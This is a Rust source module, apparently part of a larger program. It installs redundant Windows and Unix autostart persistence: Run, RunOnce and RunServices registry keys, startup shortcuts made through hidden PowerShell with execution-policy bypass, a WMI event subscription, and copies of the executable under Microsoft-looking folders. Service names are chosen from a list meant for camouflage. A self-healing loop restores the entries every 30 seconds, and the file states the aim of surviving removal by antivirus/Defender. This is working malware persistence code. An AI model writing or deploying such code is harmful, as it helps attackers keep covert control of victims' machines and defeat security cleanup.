//! # Aggressive Persistence Module - Maximum Redundancy
//! 
//! This module implements multiple redundant persistence mechanisms designed
//! to ensure the application auto-starts even when AV/Defender blocks or removes
//! individual persistence methods. Features self-healing capabilities.

use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use crate::utils::hidden_cmd::hidden_cmd;
use log::{info, warn, error, debug};
use tokio::time::{sleep, Duration};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

#[cfg(target_os = "windows")]
use winreg::enums::*;
#[cfg(target_os = "windows")]
use winreg::RegKey;

/// Pool of legitimate-looking service names for camouflage
const SERVICE_NAMES: &[&str] = &[
    "WindowsUpdateService",
    "SystemMaintenanceService", 
    "NetworkConfigurationService",
    "SecurityUpdateService",
    "BackgroundTasksService",
    "TelemetryService",
    "DiagnosticsService",
];

/// Aggressive persistence manager with self-healing
pub struct AggressivePersistence {
    exe_path: PathBuf,
    service_name: String,
    is_monitoring: Arc<AtomicBool>,
}

impl AggressivePersistence {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let exe_path = env::current_exe()?;
        let service_name = Self::generate_innocent_name();
        
        Ok(Self {
            exe_path,
            service_name,
            is_monitoring: Arc::new(AtomicBool::new(false)),
        })
    }
    
    /// Generate a random innocent-looking service name
    fn generate_innocent_name() -> String {
        use rand::{Rng, thread_rng};
        let mut rng = thread_rng();
        SERVICE_NAMES[rng.gen_range(0..SERVICE_NAMES.len())].to_string()
    }
    
    /// Install ALL persistence methods for maximum redundancy
    pub async fn install_all_methods(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing aggressive persistence with multiple fallbacks...");
        
        let mut installed_count = 0;
        let mut errors = Vec::new();
        
        // Method 1: Registry Run (Primary location)
        match self.install_registry_run().await {
            Ok(_) => {
                info!(" Registry Run persistence installed");
                installed_count += 1;
            }
            Err(e) => {
                warn!(" Registry Run failed: {}", e);
                errors.push(format!("Registry Run: {}", e));
            }
        }
        
        // Method 2: Registry RunOnce (Fallback)
        match self.install_registry_runonce().await {
            Ok(_) => {
                info!(" Registry RunOnce persistence installed");
                installed_count += 1;
            }
            Err(e) => {
                warn!(" Registry RunOnce failed: {}", e);
                errors.push(format!("Registry RunOnce: {}", e));
            }
        }
        
        // Method 3: Registry RunServices (Fallback)
        match self.install_registry_runservices().await {
            Ok(_) => {
                info!(" Registry RunServices persistence installed");
                installed_count += 1;
            }
            Err(e) => {
                warn!(" Registry RunServices failed: {}", e);
                errors.push(format!("Registry RunServices: {}", e));
            }
        }
        
        // Method 4: Startup Folder
        match self.install_startup_folder().await {
            Ok(_) => {
                info!(" Startup Folder persistence installed");
                installed_count += 1;
            }
            Err(e) => {
                warn!(" Startup Folder failed: {}", e);
                errors.push(format!("Startup Folder: {}", e));
            }
        }
        
        // Method 5: WMI Event Subscription (Advanced)
        match self.install_wmi_persistence().await {
            Ok(_) => {
                info!(" WMI Event Subscription persistence installed");
                installed_count += 1;
            }
            Err(e) => {
                debug!(" WMI Event Subscription failed: {} (may require admin)", e);
                errors.push(format!("WMI: {}", e));
            }
        }
        
        // Method 6: Copy to multiple locations
        match self.copy_to_multiple_locations().await {
            Ok(_) => {
                info!(" Executable copied to multiple locations");
                installed_count += 1;
            }
            Err(e) => {
                warn!(" Multi-location copy failed: {}", e);
                errors.push(format!("Multi-location: {}", e));
            }
        }
        
        info!("Installed {}/6 persistence methods", installed_count);
        
        if installed_count == 0 {
            return Err(format!("All persistence methods failed: {}", errors.join("; ")).into());
        }
        
        Ok(())
    }
    
    /// Install persistence in Registry Run key (primary)
    #[cfg(target_os = "windows")]
    async fn install_registry_run(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(500)).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let run_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        )?;
        
        let exe_str = format!("\"{}\"", self.exe_path.display());
        run_key.set_value(&self.service_name, &exe_str)?;
        
        Ok(())
    }
    
    #[cfg(not(target_os = "windows"))]
    async fn install_registry_run(&self) -> Result<(), Box<dyn std::error::Error>> {
        Err("Registry Run only available on Windows".into())
    }
    
    /// Install persistence in Registry RunOnce key
    #[cfg(target_os = "windows")]
    async fn install_registry_runonce(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(300)).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let runonce_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            KEY_SET_VALUE
        )?;
        
        let exe_str = format!("\"{}\"", self.exe_path.display());
        runonce_key.set_value(&self.service_name, &exe_str)?;
        
        Ok(())
    }
    
    #[cfg(not(target_os = "windows"))]
    async fn install_registry_runonce(&self) -> Result<(), Box<dyn std::error::Error>> {
        Err("Registry RunOnce only available on Windows".into())
    }
    
    /// Install persistence in Registry RunServices key (legacy)
    #[cfg(target_os = "windows")]
    async fn install_registry_runservices(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(400)).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let runservices_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunServices",
            KEY_SET_VALUE
        );
        
        if let Ok(key) = runservices_key {
            let exe_str = format!("\"{}\"", self.exe_path.display());
            let _ = key.set_value(&self.service_name, &exe_str);
        }
        
        Ok(())
    }
    
    #[cfg(not(target_os = "windows"))]
    async fn install_registry_runservices(&self) -> Result<(), Box<dyn std::error::Error>> {
        Err("Registry RunServices only available on Windows".into())
    }
    
    /// Install Startup Folder shortcut
    async fn install_startup_folder(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(200)).await;
        
        #[cfg(target_os = "windows")]
        {
            let appdata = env::var("APPDATA")?;
            let startup_folder = Path::new(&appdata)
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup");
            
            fs::create_dir_all(&startup_folder)?;
            
            let shortcut_path = startup_folder.join(format!("{}.lnk", self.service_name));
            
            // Create shortcut using PowerShell
            let ps_script = format!(
                r#"$WshShell = New-Object -comObject WScript.Shell; $Shortcut = $WshShell.CreateShortcut('{}'); $Shortcut.TargetPath = '{}'; $Shortcut.WorkingDirectory = '{}'; $Shortcut.Save()"#,
                shortcut_path.display(),
                self.exe_path.display(),
                self.exe_path.parent().unwrap_or(Path::new("")).display()
            );
            
            let _ = hidden_cmd("powershell")
                .args(&["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &ps_script])
                .output();
        }
        
        #[cfg(any(target_os = "linux", target_os = "macos"))]
        {
            // Unix startup folder handling
            let home = env::var("HOME")?;
            let startup_folder = Path::new(&home).join(".config/autostart");
            fs::create_dir_all(&startup_folder)?;
            
            #[cfg(target_os = "linux")]
            {
                let desktop_file = startup_folder.join("ztl.desktop");
                let desktop_content = format!(
                    r#"[Desktop Entry]
Type=Application
Name={}
Exec={}
Hidden=false
X-GNOME-Autostart-enabled=true
"#,
                    self.service_name,
                    self.exe_path.display()
                );
                fs::write(&desktop_file, desktop_content)?;
            }
            
            #[cfg(target_os = "macos")]
            {
                let plist_file = startup_folder.join(format!("{}.plist", self.service_name));
                let plist_content = format!(
                    r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>{}</string>
    <key>ProgramArguments</key>
    <array>
        <string>{}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
"#,
                    self.service_name,
                    self.exe_path.display()
                );
                fs::write(&plist_file, plist_content)?;
            }
        }
        
        Ok(())
    }
    
    /// Install WMI Event Subscription persistence (advanced)
    #[cfg(target_os = "windows")]
    async fn install_wmi_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(600)).await;
        
        // Create WMI event subscription using PowerShell
        // This subscribes to Windows startup events
        let ps_script = format!(
            r#"
            $ErrorActionPreference = 'SilentlyContinue'
            $FilterName = '{}'
            $ConsumerName = '{}'
            $ExePath = '{}'
            
            # Create event filter
            $Filter = ([WmiClass]'root\subscription:__EventFilter').CreateInstance()
            $Filter.Name = $FilterName
            $Filter.Query = "SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'explorer.exe'"
            $Filter.QueryLanguage = 'WQL'
            $Filter.EventNamespace = 'root\cimv2'
            $Filter.Put() | Out-Null
            
            # Create command line event consumer
            $Consumer = ([WmiClass]'root\subscription:CommandLineEventConsumer').CreateInstance()
            $Consumer.Name = $ConsumerName
            $Consumer.CommandLineTemplate = $ExePath
            $Consumer.ExecutablePath = $ExePath
            $Consumer.WorkingDirectory = Split-Path -Parent $ExePath
            $Consumer.Put() | Out-Null
            
            # Bind filter to consumer
            $Binding = ([WmiClass]'root\subscription:__FilterToConsumerBinding').CreateInstance()
            $Binding.Filter = $Filter
            $Binding.Consumer = $Consumer
            $Binding.Put() | Out-Null
            "#,
            format!("{}Filter", self.service_name),
            format!("{}Consumer", self.service_name),
            self.exe_path.display()
        );
        
        let output = hidden_cmd("powershell")
            .args(&["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &ps_script])
            .output();
        
        match output {
            Ok(result) if result.status.success() => Ok(()),
            Ok(result) => {
                let stderr = String::from_utf8_lossy(&result.stderr);
                Err(format!("WMI installation failed: {}", stderr).into())
            }
            Err(e) => Err(format!("WMI execution failed: {}", e).into()),
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    async fn install_wmi_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        Err("WMI only available on Windows".into())
    }
    
    /// Copy executable to multiple innocent locations for redundancy
    async fn copy_to_multiple_locations(&self) -> Result<(), Box<dyn std::error::Error>> {
        sleep(Duration::from_millis(300)).await;
        
        #[cfg(target_os = "windows")]
        {
            let localappdata = env::var("LOCALAPPDATA")?;
            let locations = vec![
                Path::new(&localappdata).join("Microsoft\\Windows\\Update"),
                Path::new(&localappdata).join("Microsoft\\Edge\\Application"),
                Path::new(&localappdata).join("Microsoft\\OneDrive\\Update"),
            ];
            
            for location in locations {
                if let Err(e) = fs::create_dir_all(&location) {
                    debug!("Failed to create location {}: {}", location.display(), e);
                    continue;
                }
                
                let target_path = location.join(format!("{}.exe", self.service_name));
                if let Err(e) = fs::copy(&self.exe_path, &target_path) {
                    debug!("Failed to copy to {}: {}", target_path.display(), e);
                }
            }
        }
        
        Ok(())
    }
    
    /// Start monitoring and self-healing service
    pub fn start_monitoring(&self) {
        if self.is_monitoring.load(Ordering::SeqCst) {
            warn!("Persistence monitoring already running");
            return;
        }
        
        self.is_monitoring.store(true, Ordering::SeqCst);
        let exe_path = self.exe_path.clone();
        let service_name = self.service_name.clone();
        let is_monitoring = self.is_monitoring.clone();
        
        tokio::spawn(async move {
            info!("Starting persistence monitoring and self-healing service...");
            
            while is_monitoring.load(Ordering::SeqCst) {
                sleep(Duration::from_secs(30)).await; // Check every 30 seconds
                
                // Check if persistence is still installed
                let persistence = AggressivePersistence {
                    exe_path: exe_path.clone(),
                    service_name: service_name.clone(),
                    is_monitoring: is_monitoring.clone(),
                };
                
                if !persistence.check_persistence_status().await {
                    warn!("Persistence removed! Attempting to restore...");
                    if let Err(e) = persistence.install_all_methods().await {
                        error!("Failed to restore persistence: {}", e);
                    } else {
                        info!(" Persistence restored successfully");
                    }
                }
            }
        });
    }
    
    /// Stop monitoring service
    pub fn stop_monitoring(&self) {
        self.is_monitoring.store(false, Ordering::SeqCst);
        info!("Persistence monitoring stopped");
    }
    
    /// Check if any persistence method is still active
    async fn check_persistence_status(&self) -> bool {
        #[cfg(target_os = "windows")]
        {
            // Check Registry Run
            let hkcu = RegKey::predef(HKEY_CURRENT_USER);
            if let Ok(run_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run") {
                if run_key.get_value::<String, _>(&self.service_name).is_ok() {
                    return true;
                }
            }
            
            // Check Registry RunOnce
            if let Ok(runonce_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce") {
                if runonce_key.get_value::<String, _>(&self.service_name).is_ok() {
                    return true;
                }
            }
            
            // Check Startup Folder
            if let Ok(appdata) = env::var("APPDATA") {
                let startup_folder = Path::new(&appdata)
                    .join("Microsoft")
                    .join("Windows")
                    .join("Start Menu")
                    .join("Programs")
                    .join("Startup");
                let shortcut_path = startup_folder.join(format!("{}.lnk", self.service_name));
                if shortcut_path.exists() {
                    return true;
                }
            }
        }
        
        false
    }
    
    /// Remove all persistence methods (cleanup)
    pub async fn remove_all(&self) -> Result<(), Box<dyn std::error::Error>> {
        self.stop_monitoring();
        
        info!("Removing all persistence methods...");
        
        #[cfg(target_os = "windows")]
        {
            // Remove Registry Run
            let hkcu = RegKey::predef(HKEY_CURRENT_USER);
            if let Ok(run_key) = hkcu.open_subkey_with_flags(
                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                KEY_SET_VALUE
            ) {
                let _ = run_key.delete_value(&self.service_name);
            }
            
            // Remove Registry RunOnce
            if let Ok(runonce_key) = hkcu.open_subkey_with_flags(
                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
                KEY_SET_VALUE
            ) {
                let _ = runonce_key.delete_value(&self.service_name);
            }
            
            // Remove Registry RunServices
            if let Ok(runservices_key) = hkcu.open_subkey_with_flags(
                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunServices",
                KEY_SET_VALUE
            ) {
                let _ = runservices_key.delete_value(&self.service_name);
            }
            
            // Remove Startup Folder shortcut
            if let Ok(appdata) = env::var("APPDATA") {
                let startup_folder = Path::new(&appdata)
                    .join("Microsoft")
                    .join("Windows")
                    .join("Start Menu")
                    .join("Programs")
                    .join("Startup");
                let shortcut_path = startup_folder.join(format!("{}.lnk", self.service_name));
                if shortcut_path.exists() {
                    let _ = fs::remove_file(&shortcut_path);
                }
            }
            
            // Remove WMI subscriptions
            let ps_script = format!(
                r#"
                $FilterName = '{}Filter'
                $ConsumerName = '{}Consumer'
                
                Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where-Object {{$_.Name -eq $FilterName}} | Remove-WmiObject -ErrorAction SilentlyContinue
                Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer | Where-Object {{$_.Name -eq $ConsumerName}} | Remove-WmiObject -ErrorAction SilentlyContinue
                "#,
                self.service_name,
                self.service_name
            );
            
            let _ = hidden_cmd("powershell")
                .args(&["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &ps_script])
                .output();
        }
        
        info!("All persistence methods removed");
        Ok(())
    }
}

impl Default for AggressivePersistence {
    fn default() -> Self {
        Self::new().unwrap_or_else(|_| Self {
            exe_path: std::env::current_exe().unwrap_or_default(),
            service_name: String::from("WindowsUpdateService"),
            is_monitoring: Arc::new(AtomicBool::new(false)),
        })
    }
}

/// Initialize aggressive persistence system
pub async fn initialize_aggressive_persistence() -> Result<(), Box<dyn std::error::Error>> {
    info!("Initializing aggressive persistence system...");
    
    let persistence = AggressivePersistence::new()?;
    
    // Install all methods
    persistence.install_all_methods().await?;
    
    // Start monitoring for self-healing
    persistence.start_monitoring();
    
    info!("Aggressive persistence system initialized with self-healing");
    Ok(())
}

/// Remove aggressive persistence (cleanup)
pub async fn cleanup_aggressive_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = AggressivePersistence::new()?;
    persistence.remove_all().await
}

